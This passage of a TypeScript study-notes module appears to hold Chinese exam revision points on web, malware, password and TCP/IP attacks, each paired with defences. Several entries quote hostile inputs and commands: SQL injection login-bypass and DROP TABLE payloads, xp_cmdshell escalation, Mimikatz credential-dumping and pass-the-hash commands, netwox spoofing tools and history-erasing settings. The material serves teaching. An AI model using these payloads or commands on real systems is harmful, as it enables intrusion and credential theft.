import type { DetailedLecture, KnowledgePoint } from '@/types/subject';

/** 第 5–9 章（m5–m9）核心考点列表（kp24–kp50，保留稳定 ID 并补齐全部课件细节） */
export const KNOWLEDGE_POINTS_PART2: KnowledgePoint[] = [
  // ==================== 第5章：Web应用安全攻防 (m5) ====================
  {
    id: 'kp24',
    module: 'm5',
    level: '理解',
    title: 'Web 体系结构（B/S 与 MVC 三层）、HTTP/HTTPS 与攻击路线',
    summary:
      '现代 Web 采用浏览器/服务器（B/S）与 MVC 三层解耦架构，其安全威胁贯穿网络层、系统层、Web 服务软件层、Web 应用层及数据层。',
    details: [
      '架构与协议：表示层（HTML/CSS/JS）→ 业务逻辑层（ASP/PHP/JSP/Java 等）→ 数据访问层（MySQL/MS SQL Server 等）；HTTP（TCP 80，无状态明文传输）vs HTTPS（TCP 443，基于 SSL/TLS 加密认证）。',
      '五层 Web 攻击路线：信息收集（手工审查/站点镜像/Google Hacking）→ 漏洞探测 → 攻击 Web 服务器软件（如早期 IIS `+.htr`、`::$DATA` 源码泄露）→ 攻击 Web 应用程序（SQLi/XSS/CSRF/文件上传/命令注入）→ 攻击 Web 数据内容（窃密/篡改/挂马）。',
      '各层核心威胁对照：网络层面临窃听与身份假冒；系统层面临远程/本地渗透；服务层面临 Web 服务器漏洞；应用层面临注入与 XSS；数据层面临敏感泄露与内容篡改。',
    ],
    examTip:
      '区分攻击目标层次：IIS `::$DATA` 属于攻击 Web 服务器软件；SQL 注入攻击 Web 应用数据访问层；XSS 通过 Web 应用攻击其他浏览器用户。',
  },
  {
    id: 'kp25',
    module: 'm5',
    level: '分析',
    title: '代码注入原理与 SQL 注入成因、五类 Payload 及典型语句分析',
    summary:
      '代码注入源于输入验证不完善，导致用户输入被后台当作可执行指令运行；SQL 注入专攻数据访问层，按回显方式分为联合、布尔盲注、时间盲注、报错与堆叠五类。',
    details: [
      '代码注入家族：包含 SQL 注入、PHP/ASP 注入（植入 Webshell）、Shell 命令注入以及 LDAP/XPath/XML/SSI 注入。',
      'SQL 注入成因：未过滤或转义特殊字符（单引号、反引号、分号、`%` 等），或未严格检查参数数据类型，导致动态拼接破坏原 SQL 语法树。',
      '课件典型语句：① 认证绕过：输入 `huangrong\' OR \'1\'=\'1` 使条件恒真；② 堆叠删表：整型参数未检类型时 `WHERE id = 1; DROP TABLE accounts;` 直接删表；③ 五类注入扩展：联合查询（`UNION SELECT`）、布尔盲注、时间盲注（`SLEEP`/`WAITFOR DELAY`）、报错注入（`extractvalue`）与堆叠注入。',
      '五大危害：窃取敏感数据/拖库、绕过身份认证、篡改或删库、上传 Webshell 后门、借助数据库扩展存储过程本地提权控制整台服务器。',
    ],
    examTip:
      '考题常给出一段带字符串拼接的 SQL 代码让你构造绕过登录或删表 Payload，务必注意闭合原有单引号并保持尾部语法合法！',
  },
  {
    id: 'kp26',
    module: 'm5',
    level: '应用',
    title: 'SQL 注入五步实战流程、自动化工具与 JDBC 预编译防御代码',
    summary:
      '完整 SQL 注入遵循“发现注入点 → 判库 → 二分法猜解口令 → 上传后门/拖库 → 提权与扩展存储过程”五步链条，根治方案在于参数化预编译与代码数据分离。',
    details: [
      '五步攻击流程：① **发现注入点**（整型 `\'` / `and 1=1` / `and 1=2`；字符型 `\'` / `\' and \'1\'=\'1` / `\' and \'1\'=\'2`）；② **判断数据库类型**（系统变量 `db_name()`/`user`/`basedir` 或系统表 ACCESS `msysobjects`、SQL Server `sysobjects`、MySQL `mysql`）；③ **二分法猜解口令**（表名→列名→`len()`→`asc(mid())`）；④ **上传后门/拖库**（如 SQL Server `bcp` 导 ASP 后门）；⑤ **本地提权**（`sa` 权限调 `xp_cmdshell` 加管理员用户）。',
      '自动化工具：主流工具 **SQLMap**（`--dbs` / `--tables` / `--dump`），以及 Pangolin、阿D、NBSI、HDSI、SPIKE Proxy。',
      '防御体系（“限制、拒绝、净化”）：核心是**参数化查询 / 预编译 SQL（如 Java JDBC `PreparedStatement`、PHP PDO）/ 存储过程**；严格输入验证（URLScan、PHP `filter_input()`/`filter_var()`）；数据库**最小权限原则**；禁明文存口令；关闭详细错误回显。',
    ],
    examTip:
      '必考辨析：ACCESS 系统表为 `msysobjects`，MS SQL Server 为 `sysobjects`，MySQL 为 `mysql`；防御 SQL 注入最根本的技术手段是参数化查询/预编译 SQL！',
  },
  {
    id: 'kp27',
    module: 'm5',
    level: '辨析',
    title: '跨站脚本攻击（XSS）原理、与代码注入对比及三种类型 PoC',
    summary:
      'XSS 与代码注入拥有相同的“输入未净化”漏洞根源，但代码注入攻击 Web 服务器本身，而 XSS 借受信任网站向其他浏览器访问者投递并执行恶意客户端脚本。',
    details: [
      'XSS vs 代码注入：相同点在于 Web 应用均未对非预期输入做全面校验与净化；**核心差异在最终攻击目标**——代码注入攻陷 Web 服务器/数据库，XSS 攻击的是浏览该站点的**其他普通用户浏览器**。',
      '持久性（存储型）XSS：恶意脚本持久化写入后台数据库（论坛帖子、留言板、博客），所有浏览该页面的用户均自动中招，波及面最广、危害最大。',
      '非持久性（反射型）XSS：恶意脚本嵌在 URL 参数中，后台原样反射回响应页面，不落库，常结合社工邮件诱骗点击触发。',
      'DOM-based XSS（本地型）：不依赖服务端把脚本拼入 HTML，而是前端 JS 直接读取 `location.hash`/`search` 等不可信源并经 `innerHTML`/`document.write` 写入 DOM 触发。',
    ],
    examTip:
      '高频简答：准确说出 XSS 与 SQL 注入的“同源异靶”关系，以及存储型、反射型、DOM 型三类 XSS 在数据落库与触发路径上的核心区别！',
  },
  {
    id: 'kp28',
    module: 'm5',
    level: '应用',
    title: 'XSS 典型载荷（Cookie 窃取/挂马/AJAX 蠕虫）与 CSP/HttpOnly 防护',
    summary:
      '一旦恶意 JavaScript 在受害者浏览器同源上下文中运行，即可窃取会话 Cookie、冒充用户操作、隐蔽挂马甚至借 AJAX 实现自我复制式 XSS 蠕虫爆发。',
    details: [
      '四大典型载荷：① **窃取 Cookie 与会话劫持**（`document.cookie` 经 `location` 或 `<img>` 外带）；② **假冒身份操作**（利用窃得的 `sid` 伪造 HTTP POST 请求发帖/改密）；③ **网页挂马**（零宽高 `<iframe height=0 width=0>` 静默加载网马页）；④ **XSS 蠕虫**（`XMLHttpRequest` / AJAX 携带当前用户 Cookie 自动发布含自身脚本的新帖裂变传播）。',
      '服务端防御（“限制、拒绝、净化”）：严格输入白名单验证 + **输出净化编码（`HTMLEncode()`）** + 下发 **CSP（Content-Security-Policy）** 响应头限制外源脚本执行。',
      '客户端/会话防御：敏感会话 Cookie 强制设置 **`HttpOnly`**（禁 JS 读 `document.cookie`）+ `Secure` + `SameSite`（同时配合防御 CSRF，见 `kp54`）。',
    ],
    examTip:
      '牢记防御 XSS 的核心组合：服务端**输出编码 `HTMLEncode()`** + **CSP**，Cookie 层开启 **`HttpOnly`**（防止 JS 读取会话令牌）！',
  },
  {
    id: 'kp29',
    module: 'm5',
    level: '应用',
    title: 'Web 钓鱼欺骗技巧（IDN 同形异义）、网页木马与浏览器防护',
    summary:
      '浏览器端安全威胁集中表现为高度伪装的钓鱼站点与利用客户端漏洞静默植入的网页木马（Drive-by Download），需要技术认证与用户警觉协同应对。',
    details: [
      '钓鱼五类欺骗技巧：IP 代替域名、形似域名（`1enovo.com` vs `lenovo.com`、`shoufan.com` vs `shoufang.com.cn`）、**IDN 同形异义 URL（RFC 3492 Punycode `xn--`）**、URL 编码混淆、以及篡改受害者本地 `hosts` 文件。',
      '身份认证安全强度排序与钓鱼防范：**硬件 U 盾 > 软件证书 > 纯静态口令**；核对真实域名、关键网站手动键入书签访问、开启浏览器反钓鱼识别并及时修补漏洞。',
      '网页木马（Drive-by Download，网马）：利用浏览器或插件漏洞（如 MS06-014、MS07-017 ANI 动画光标漏洞），通过多层隐藏 `<iframe>`/`<script>` 跳转感染链静默下载执行木马。防范核心为自动更新补丁、多进程沙箱浏览器与杀软实时监控。',
    ],
    examTip:
      '记住认证方式安全性排序（硬件 U 盾 > 软证书 > 口令）及 IDN 同形异义 URL（Punycode，RFC 3492）的视觉欺骗原理！',
  },

  // ==================== 第6章：恶意代码与木马隐藏 (m6) ====================
  {
    id: 'kp30',
    module: 'm6',
    level: '辨析',
    title: '恶意代码分类体系对比（病毒/蠕虫/木马/间谍软件/Rootkit）',
    summary:
      '恶意代码（Malware）是未经授权带来危害结果的程序总称，不同类别在“是否依赖宿主文件、是否主动繁殖传播、核心危害意图”上存在清晰界限。',
    details: [
      '计算机病毒（Virus）：**自我复制并感染其他宿主文件**（前附着、插入、覆盖、后附着）；典型案例：CIH（改写 MBR/BIOS）、Melissa（Word 宏邮件病毒）、熊猫烧香（感染 PE）。',
      '计算机蠕虫（Worm）：**无需依附宿主，独立运行并主动利用网络/漏洞/邮件/P2P 传播副本**；典型案例：Code Red（IIS）、SQL Slammer（SQL Server 溢出，`0x42B0C9DC` `jmp esp`）、ILOVEYOU（`.TXT.vbs` 邮件蠕虫）。',
      '特洛伊木马（Trojan）：**一般不自我繁殖**，伪装正常软件诱骗运行，开放后门远控或窃密（冰河、SubSeven、灰鸽子、NetBull、广外女生）。',
      '间谍软件（Spyware）与灰色软件：采集按键/Cookie/屏幕外传；分恶意间谍软件（特征库 `LPT$VPN.xxx`，默认查杀）与合法厂商灰色软件（特征库 `TMAPTN.PTN`，默认关闭）。',
      '逻辑炸弹与 Rootkit/Bootkit：逻辑炸弹按条件触发破坏；Rootkit/Bootkit 专注隐藏痕迹长期潜伏。趋势：地域定向化、逼近零日攻击、多形态融合。',
    ],
    examTip:
      '最常考的三者区分：病毒=寄生宿主+感染文件；蠕虫=独立体+网络主动繁殖；木马=伪装诱骗+远程控密且不主动繁殖。',
  },
  {
    id: 'kp31',
    module: 'm6',
    level: '理解',
    title: '恶意代码攻击模型、常见传播途径与五大隐性行为',
    summary:
      '恶意代码侵入系统通常经历“传播进入 → 修改设置自启动 → 激活破坏/隐性载荷”三步，辨识强传播渠道与五大隐性行为是防御与应急响应的基础。',
    details: [
      '五大强传播途径：① **电子邮件**（HTML 脚本或附件借通讯录扩散）；② **网络共享**（扫描 `ADMIN$`/`IPC$`/`C$` 默认共享 + 弱口令）；③ **P2P/网盘共享**（伪装游戏/注册机）；④ **系统及软件漏洞**（MS03-026 RPC-DCOM、MS03-007 WebDAV、MS04-011 LSASS 振荡波、MS17-010）；⑤ **移动磁盘传播**。',
      '弱传播（非繁殖型）进入途径：网页挂马、软件捆绑、用户直接误运行、由下载器（Downloader）释放。注意：除引导区病毒外，均须获得执行机会才能生效。',
      '恶意代码五大隐性行为：① **下载与后门（Downloader & Backdoor）**；② **信息收集（Stealer，SMTP 外发账密）**；③ **文件感染（Infector）**；④ **网络攻击（Attacker，漏洞扫描/DDoS/ARP 欺骗）**；⑤ **自身隐藏（Hide & Rootkit，设隐藏/系统/只读属性或加载 `.SYS` 驱动）**。',
    ],
    examTip:
      '注意课件强调：除引导区病毒外，其他恶意代码都必须在系统中获得执行机会才能生效；需区分“强传播途径”与木马常用的“非传播进入途径”。',
  },
  {
    id: 'kp32',
    module: 'm6',
    level: '熟记',
    title: '恶意代码自启动机制、隐蔽注册表全项与路径优先级劫持',
    summary:
      '为在系统重启后持久驻留，恶意代码广泛篡改注册表启动项、文件关联、Winlogon、AppInit、BHO、系统服务、屏保及配置文件，并以进程/DLL/驱动三种形态寄宿。',
    details: [
      '① **注册表核心启动位置**：`Run`/`RunOnce`/`RunServices`/`RunOnceEx`；文件关联劫持（`HKCR\\exefile\\shell\\open\\command`、`txtfile`）；系统服务（`HKLM\\SYSTEM\\CurrentControlSet\\Services`）；`Winlogon`（`Shell`/`Userinit`/`Notify`）；$$\\texttt{AppInit\\_DLLs}$$；**BHO** 浏览器辅助对象；屏幕保护程序（`.scr` / `SCRNSAVE.EXE`）。',
      '② **配置文件、批处理与启动文件夹**：`wininit.ini`（`[Rename]`）、`win.ini`（`[windows]` 的 `load=`/`run=`）、`system.ini`（`[boot]` 的 `Shell=`）；`winstart.bat`/`autoexec.bat`；用户 `StartUp` 与公共 `Common StartUp`。',
      '③ **路径优先级劫持**：利用系统搜索顺序放置同名恶意可执行文件或 DLL（如 Code Red 在 `C:\\`、`D:\\` 放置仿冒 `EXPLORER.EXE`）。',
      '④ **三大运行加载形态**：独立进程/服务（`.EXE`）、注入白进程的动态库（`.DLL`/`.OCX`）、内核驱动（`.SYS`）。',
    ],
    examTip:
      '应急排查主机自启动必查注册表 Run/文件关联/服务/Winlogon/AppInit/BHO、启动目录、系统 ini/批处理及异常 `.DLL`/`.SYS` 模块。',
  },
  {
    id: 'kp33',
    module: 'm6',
    level: '分析',
    title: '特洛伊木马的工作方式（Mini 木马）、植入保活与五大连接技术',
    summary:
      '特洛伊木马以“隐蔽潜伏、非授权远程控制”为核心特征，历经五代演进，在植入伪装与穿透防火墙回连机制上不断升级，是维持访问权限的主力工具。',
    details: [
      '工作方式与特点：非法驻留窃密/远控，三大特点为**隐蔽性强、潜伏/保活能力强、非授权性**；一般为 **C/S 模式**（“口令邮差”无需客户端）；对比远程管理软件差异在于“隐蔽性与非授权性”。',
      '植入伪装与保活：伪装图片/游戏、程序捆绑、**白加黑**、`system32` 高仿系统名（`Svch0st.exe` vs `Svchost.exe`、`Kernel16.DLL` vs `Kernel32.DLL`、`Spo0lsv.exe`），以及**冰河双进程相互守护**（`Kernel32.exe` 与劫持 `.txt` 关联的 `Sysexplr.exe` 互检修复）。',
      '五大连接建立技术：① 正向监听端口（Mini 木马 TCP Socket）；② **全反弹/半反弹端口型**（服务端主动连控制端 TCP 80/443 穿透 NAT；半反弹借肉鸡中转指令）；③ **合并端口木马**（替换 DLL 复用已有服务端口）；④ **ICMP 协议通信**（无端口，指令藏 ICMP 载荷）；⑤ **原始套接字嗅探型**（仅监听特定暗号包唤醒）。',
    ],
    examTip:
      '高频考点：全反弹端口型木马由受害机“主动向外连接”控制端穿透 NAT/入站防火墙，但会暴露控制者 IP；半反弹借肉鸡中转命令但回传阶段仍需关注 IP 隐藏！',
  },
  {
    id: 'kp34',
    module: 'm6',
    level: '分析',
    title: 'Rootkit 三层分类、Hook 链隐藏伪代码与远程线程注入',
    summary:
      'Rootkit 通过替换系统工具或深度钩挂内核函数（Hook）向管理员隐瞒文件、进程、连接与驱动模块，Windows 木马亦常用远程线程注入实现无独立进程隐藏。',
    details: [
      'Rootkit 三层分类：① **应用级**（替换 `login`/`ps`/`ls`/`netstat`）；② **内核级**（Linux 分 **LKM Rootkit** 与直接改写 `/dev/mem`、`/dev/kmem` 的 **非 LKM Rootkit**）；③ **硬件级（BIOS Bootkit）**。',
      'Hook 本质与分类：本质是调用链上的“**中间人**”。分代码修改型（**Inline-Hook**）、表修改型（导入/导出/虚表、**SSDT Hook**、**IDT Hook** `sidt` 修改表项地址）与其他（异常处理/`DR` 调试寄存器 `int 0x1`）。',
      'Linux 内核隐藏接口：`sys_getdents64`（隐藏文件）、`/proc`（隐藏进程）、`sys_read`/`tcp4_seq_show`（隐藏连接）、`sys_query_module`/`list_del` 链表摘除（隐藏模块）、`sys_ioctl` `SIOCGIFFLAGS`（隐藏混杂模式）；日志擦除涉及 `/var/log/messages`、`lastlog`、`utmp`、`wtmp` 与 `HISTFILE=/dev/null`。',
      'Windows 进程隐藏：远程线程注入（`OpenProcess` → `VirtualAllocEx` → `WriteProcessMemory` → `CreateRemoteThread`）与挂接 PSAPI；恶意代码查杀与灰鸽子排查流程详见 `kp55`。',
    ],
    examTip:
      '区分表修改 IDT Hook（改表项中处理函数地址）与 Inline-Hook（顺表项改函数入口指令代码），牢记 `sys_getdents64` 隐藏文件与 `list_del` 摘链！',
  },

  // ==================== 第7章：口令攻击与认证防护 (m7) ====================
  {
    id: 'kp35',
    module: 'm7',
    level: '计算',
    title: '身份认证 4W 方式、口令地位与穷举搜索空间计算',
    summary:
      '身份认证只允许合法授权主体访问资源，口令被称为网络安全的“头等大事、最后底线”；口令安全的技术核心在于通过长度与字符集显著提高穷举时间代价。',
    details: [
      '4W 身份认证体系：① **What do you know**（所知：口令）；② **What do you have**（所持：智能卡/微信/学生证/身份证）；③ **Who you are**（所具：指纹/虹膜）；④ **Where you are**（所在：各地消费券/校内 IP 范围）。',
      '口令搜索空间公式：若字符集大小为 $$C$$、口令长度为 $$L$$，则穷举组合数为 $$N = C^L$$。',
      '课件量化对比：7 位纯数字空间仅 $$10^7$$；若混用数字（10）+ 小写（26）+ 大写（26）+ 特殊符号（32）共 94 字符，7 位口令跃升至 $$(10+26+26+32)^7 = 94^7 \\approx 6.48 \\times 10^{13}$$（课件近似记 $$6 \\times 10^{13}$$）。',
    ],
    formula: '$$N = C^L \\quad \\Longrightarrow \\quad 10^7 \\text{ vs } (10+26+26+32)^7 \\approx 6 \\times 10^{13}$$',
    examTip:
      '记住 4W 四维度（know/have/are/where）及课件 7 位口令空间对比：纯数字 $$10^7$$ vs 94 字符集 $$94^7 \\approx 6 \\times 10^{13}$$。',
  },
  {
    id: 'kp36',
    module: 'm7',
    level: '辨析',
    title: '口令攻击方法分类、彩虹表（H/R 链时空权衡）与常用工具',
    summary:
      '口令攻击划分为“主动猜解”与“被动截获”两大阵营；彩虹表通过预计算哈希-归约交替链实现“以空间换时间”，极速离线破解未加盐哈希。',
    details: [
      '主动口令攻击：① **字典攻击**（`pydictor` 生成定制/社工字典、`L0phtCrack`）；② **强力/组合攻击**（穷举字符空间，如 `ARCHPR` 破离线加密压缩包）；③ **彩虹表攻击**（交替迭代哈希函数 `H` 与归约函数 `R`，只存链首明文与链尾哈希，查表逆推；工具：`Ophcrack`、`RainbowCrack` `.rt` 支持 CUDA、`Free Rainbow Tables` `.rti` 支持分布式）。',
      '被动截获攻击：① **欺骗/钓鱼**（Phishing = Fishing & Phone，高仿网站/客户端/端口重定向）；② **网络嗅探**（`Wireshark` 抓 HTTP/FTP/Telnet 明文凭证）；③ **键盘记录**。',
      '其他 Windows 经典口令工具：`NTSweep`、`NTCrack`、`PWDump`、`Mimikatz`。',
    ],
    examTip:
      '高频辨析：彩虹表本质是“以空间换时间”的预计算链式压缩映射表，仅对**未加盐（No Salt）**的哈希有效；加盐后通用彩虹表即失效！',
  },
  {
    id: 'kp37',
    module: 'm7',
    level: '分析',
    title: 'Windows LM vs NTLM 哈希生成代码、质询-应答与 Pass-the-Hash',
    summary:
      'LM 存在致命的大小写折叠与 7 字节分段 DES 漏洞；NTLM 升级为 Unicode + MD4 与质询-应答避免散列入网，但攻击者一旦窃得 NTLM 哈希仍可实施 Pass-the-Hash（哈希传递）。',
    details: [
      'LM 四大缺陷：① 全转大写；② 截断/补空至 14 字节；③ **拆成两个 7 字节独立分组**分别作 DES 密钥加密固定 64 位 `"Magic"`（`KGS!@#$%`）常量再拼接，**无论口令多长最大破解长度仅 7 字节**；④ 挑战值明文传递。',
      'NTLM 改进：原始口令转 **Unicode（UTF-16LE）**后执行 **MD4** 散列得 128 位哈希；网络认证采用质询-应答（Challenge-Response）七步流，**口令散列全程不在网络中传输**。',
      'Pass-the-Hash（PTH，哈希传递）：因 NTLM 认证直接使用“口令散列”参与加密运算而无需明文，攻击者窃得目标的 NTLM 哈希后，无需耗费时间破解出明文即可直接用该哈希构造有效应答实现横向移动登录（如 Mimikatz `sekurlsa::pth`）。',
    ],
    examTip:
      '记住 LM 的 `"Magic"` 常量是 `KGS!@#$%`，最大破解瓶颈仅 7 字节；NTLM 用 UTF-16LE + MD4，散列虽不入网但易受 PTH 攻击！',
  },
  {
    id: 'kp38',
    module: 'm7',
    level: '应用',
    title: 'Windows SAM/Mimikatz WDigest 与 Linux `/etc/shadow` 结构解析',
    summary:
      'Windows 本地哈希存于 SAM、旧版明文缓存于 `lsass` 的 WDigest；Linux 则将口令与过期策略分离存储在权限 `0640/0000` 的 `/etc/shadow` 九字段文件中。',
    details: [
      'Windows SAM 三大存储位置：`%SystemRoot%\\system32\\config\\SAM`、`%SystemRoot%\\repair\\SAM._`、注册表 `HKLM\\SAM`（仅 SYSTEM 可读）。',
      'Mimikatz 原理与命令：WDigest SSP 为兼容 RFC 2069/2617 HTTP 摘要认证，在 `lsass.exe` 内存中用 AES/3DES 缓存登录明文；管理员执行 `privilege::debug` → `sekurlsa::logonPasswords` 提取。**Win10 及以上默认关闭**（设 `UseLogonCredential=1` 可开启）。',
      'Linux `/etc/shadow` 结构：每行 9 个冒号分隔字段（用户名、带算法前缀与随机盐的哈希、上次改密天数、最短期限、最长期限、警告天数、宽限期、失效日期、保留）；常见前缀 `$1$`=MD5、`$2a$`/`$2b$`=bcrypt、`$5$`=SHA-256、**`$6$`=SHA-512**、`$y$`=yescrypt。',
    ],
    examTip:
      '熟记 Mimikatz 读取进程为 `lsass.exe`，Linux `/etc/shadow` 共 9 字段且 `$6$` 代表 SHA-512 加盐哈希！',
  },
  {
    id: 'kp39',
    module: 'm7',
    level: '应用',
    title: '口令安全防护（加盐慢哈希代码对比、Windows 策略与系统加固）',
    summary:
      '现代口令存储必须从裸快速哈希全面升级为“每用户独立随机盐 + 慢哈希/内存硬化算法”（Argon2id/bcrypt/PBKDF2），并配合 Windows 五项本地安全策略与底层加固。',
    details: [
      '加盐（Salt）与慢哈希：$$H(\\text{Password} \\parallel \\text{Salt})$$ 使同密不同哈希彻底瓦解彩虹表；同时采用高计算/内存开销的慢哈希算法（**PBKDF2 / bcrypt / scrypt / Argon2id**），压制现代 GPU 每秒百亿次暴力穷举。',
      'Windows 本地安全策略五大配置：① 密码长度最小值（禁设 0 空密）；② 密码必须符合复杂性要求（**≥ 6 字符、5 类中至少 3 类、不含用户名连续 ≥ 3 字符**）；③ 强制密码历史；④ 最长（0–999 天）/最短使用期限（防快速连改绕回旧密）；⑤ 账户锁定策略。',
      '系统级防口令猜测加固：分区采用 **NTFS**、管理默认账户、禁用不必要服务、关闭闲置端口、禁止建立匿名空连接。',
    ],
    formula: '$$h = H(\\text{Password} \\parallel \\text{Salt}) \\quad ; \\quad \\text{推荐：PBKDF2 / bcrypt / Argon2id}$$',
    examTip:
      '高频细节：Windows 密码复杂性是“长度 ≥ 6 + 5 类取 3 类 + 不含用户名连续 ≥ 3 字符”；密码最短使用期限配合强制密码历史防绕回旧密码！',
  },

  // ==================== 第8章：假消息与协议栈攻击 (m8) ====================
  {
    id: 'kp40',
    module: 'm8',
    level: '理解',
    title: 'TCP/IP 协议栈安全缺陷、四大攻击模式、MITM 与报文构造工具',
    summary:
      '早期 TCP/IP 协议优先追求互联互通而缺乏认证与加密，衍生出被动截获、篡改、中断、伪造四大模式及融合三者的中间人攻击（MITM）。',
    details: [
      '四大基本模式：被动截获（嗅探/监听，破机密性）、篡改（Tampering，破完整性）、中断（DoS，破可用性）、伪造（Spoofing，破真实性）。',
      '中间人攻击（MITM）：Mallory 分别与 Alice、Bob 建独立会话双向转发，同时实施截获、篡改与双方欺骗；课程以“象棋小白约战两位大师”、第六章函数 Hook 及 1994 年米特尼克拦截克利夫特 Hicom 电邮 0day 报告为例。',
      '报文构造与欺骗工具链：Raw Socket、C 语言 **`Libnet`**、Python **`Scapy`**、以及多功能工具箱 **`Netwox`**（`41` IP/ICMP 欺骗、`76` SYN Flood、`78` TCP RST、`86` ICMP 重定向）。',
    ],
    examTip:
      '牢记 `Netwox` 四大高频工具号：`41` = 伪造 IP/ICMP 包、`76` = SYN Flood、`78` = TCP RST、`86` = ICMP 路由重定向！',
  },
  {
    id: 'kp41',
    module: 'm8',
    level: '分析',
    title: 'IP 源地址欺骗（On-Path/Off-Path 盲攻条件）、`netwox 41` 与诱饵扫描',
    summary:
      '由于路由器转发仅参考目的 IP 而绝不核验源 IP 真实性，攻击者可任意伪造源 IP；在 Off-Path 盲攻场景下必须同时实施 DoS 压制与 ISN 序列号预测。',
    details: [
      '核心原理：类似早期平信不核验寄件人，路由器仅按目的 IP 查表转发而不验证源 IP。',
      '两种欺骗模式：① **On-Path**（位于网关或经 ARP/ICMP 劫持，可直接嗅探回包）；② **Off-Path 盲攻击**（1985 Robert Morris 提出，1994 米特尼克攻陷下村勉主机）：须满足① **先对受信任主机 B 发动 DoS**（防 B 回 `RST` 毁连接）；② 采样并成功**猜测目标服务器 C 的 ISN** 盲发 `ACK = 猜测 ISN + 1`。下村勉最终靠 `tcpdump` 日志异常与人工排查破案。',
      '应用场景与工具：DoS/反射放大、`nmap -D` 诱饵混淆扫描（“法不责众”）、绕过 IP 信任（r-services）；`netwox 41` 伪造 ICMP 源地址报文。',
      '四大防护措施：① **随机化 ISN**；② 摒弃基于 IP 的信任策略；③ **IPsec/HTTPS** 加密；④ 路由器启用**入站/出站过滤（Ingress / Egress Filtering）**。',
    ],
    examTip:
      '大题高频：Off-Path IP 欺骗盲攻击为何必须先对受信任主机 B 发动 DoS？答：若 B 正常运行，收到服务器 C 的非预期 `SYN+ACK` 会自动回发 `RST` 撕毁伪造连接！',
  },
  {
    id: 'kp42',
    module: 'm8',
    level: '分析',
    title: 'ARP 协议机制（RFC 826）、三种欺骗方式与 Scapy 演示',
    summary:
      'ARP 协议负责局域网内 IP 到 MAC 的解析，因广播问询无身份认证且动态缓存允许主动未请求刷写，成为交换网嗅探与 MITM 劫持的首选跳板。',
    details: [
      'ARP 报文结构（RFC 826，1982）：硬件类型 `0x1`（以太网）、协议类型 `0x0800`（IPv4）、操作码 **Request `0x1` / Reply `0x2`**，核心四元组 SHA（发送方 MAC）、SPA（发送方 IP）、THA（目标 MAC）、TPA（目标 IP）。',
      '三种欺骗方式（课件“黄蓉交作业”三场景）：① **抢答查询**（监听广播请求后抢答假 MAC）；② **主动投毒应答**（无请求主动发伪造 Reply 覆写缓存）；③ **网关 ARP 欺骗（双向投毒 MITM）**（双向伪装主机与网关并**开启攻击机 IP 转发**防止断网）。',
      '危害与防护：内网嗅探、TCP 会话劫持、ARP 病毒与挂马；防御用**静态绑定 `arp -s IP MAC`**、ARP 防火墙/交换机 DAI、VLAN 分段及上层 HTTPS/SSH 加密。',
    ],
    examTip:
      '注意双向网关 ARP 欺骗不断网窃听的关键：攻击机双向投毒的同时必须开启自身的**数据包路由转发功能**！',
  },
  {
    id: 'kp43',
    module: 'm8',
    level: '分析',
    title: 'ICMP 路由重定向攻击（`netwox 86` 与路由表对比）及防御',
    summary:
      'ICMP 重定向缺乏源身份认证，攻击者可冒充默认网关向受害主机注入伪造“应使用的新路由器 IP”报文，在三层篡改其路由表实现路径劫持。',
    details: [
      '报文格式：包含类型（Type=5）、代码（Code=0–3）、校验和、**应使用的路由器 IP 地址**、以及触发重定向的原始 IP 首部与前 8 字节载荷。',
      '攻击过程与 `netwox 86`：攻击机冒充合法网关 `172.31.4.1`，向受害机 `172.31.4.200` 发送 ICMP Redirect 将下一跳设为攻击机 `172.31.4.210`，开启攻击机 IP 转发即转为 On-Path 状态（注意若攻击机内核亦发重定向则会告知真网关更快导致“谎言还是真话”回弹现象）。',
      '防护措施：主机内核与防火墙过滤/禁用不可信的 ICMP 重定向报文、校验是否确来自本地合法网关，并叠加端到端加密协议。',
    ],
    examTip:
      '对比层级：ARP 欺骗污染二层 **IP-MAC 缓存表**；ICMP 重定向污染三层**主机路由表**（`route print` 可直接观察新增的 `/32` 劫持条目）！',
  },
  {
    id: 'kp44',
    module: 'm8',
    level: '计算',
    title: 'TCP RST 攻击原理（`netwox 78`）、生效双条件与盲攻复杂度',
    summary:
      '伪造合法 TCP RST 报文可瞬间强行掐断通信会话，其核心门槛在于四元组完全匹配且序列号（SEQ）落入接收窗口内。',
    details: [
      '正常 RST 产生与状态机响应：未建连收包、关闭端口收 SYN、异常 SEQ/ACK 触发。收到有效 SEQ 的 RST 后：`LISTEN` 忽略、**`SYN_RECEIVED` 退回 `LISTEN`**、**`ESTABLISHED` 及其他状态直接进入 `CLOSE`**。',
      '生效双条件与工具：① **四元组完全一致**；② **`SEQ` 在当前接收窗口内**。On-Path 可嗅探双向发 RST（`netwox 78 -i "172.*.*.188"`）。',
      'Off-Path 盲攻复杂度：须同时猜 32 位 SEQ（$$2^{32}$$）与 16 位随机源端口（$$2^{16}$$），空间达 $$2^{48}$$；Cisco 学者测算 62.5 Kpps 耗时 **142 年**，实际不可行。',
      '应用场景：恶意 DoS、重置入侵连接、云厂商关闭未备案站点（On-Path）、防火墙/GFW 阻断。',
    ],
    formula: '$$\\text{Off-Path 空间} = 2^{32}\\text{ (SEQ)} \\times 2^{16}\\text{ (源端口)} = 2^{48}$$',
    examTip:
      '单方面配置客户端忽略 RST 无法抵御 On-Path 攻击，因为攻击者会**同时向客户端和服务器端双向发送伪造 RST**！',
  },
  {
    id: 'kp45',
    module: 'm8',
    level: '分析',
    title: 'On-Path DNS 欺骗（竞赛法则）、有状态防火墙与分层安全协议栈',
    summary:
      'On-Path DNS 欺骗借更短链路延迟抢先投递虚假解析结果；TCP/IP 全局加固须依托接口层、网络层、传输层、应用层四层安全协议协同。',
    details: [
      'On-Path DNS 欺骗：嗅探查询直接获取 IP、源端口、QueryID 与域名，毫秒级抢发虚假应答；依**竞赛法则**先到的伪造包被采纳、后到的真应答被丢弃（Off-Path Kaminsky 缓存投毒与 SSL 剥离详见 `kp56`）。',
      '有状态防火墙（三次握手代理）：代后端服务器完成三次握手，维护 **NEW / GOOD / BAD** 连接状态表，仅把 GOOD 合法会话转发给后端。',
      '分层安全协议栈：接口层 **WPA/WPA2、802.1X**；网络层 **IPsec**（**AH** 完整性/认证/抗重放不加密；**ESP** 额外提供**机密性**）；传输层 **TLS/SSL**；应用层 **HTTPS/SSH/SFTP/S/MIME/SET/DNSSEC**。**IPv6 取消了 ARP**，大地址空间抑制扫描并原生增强加密，但欺骗威胁并未彻底消失。',
    ],
    examTip:
      '必考对比：IPsec 中 AH **不提供机密性**，ESP **提供机密性 + 完整性 + 认证 + 抗重放**；IPv6 中已没有 ARP 协议！',
  },

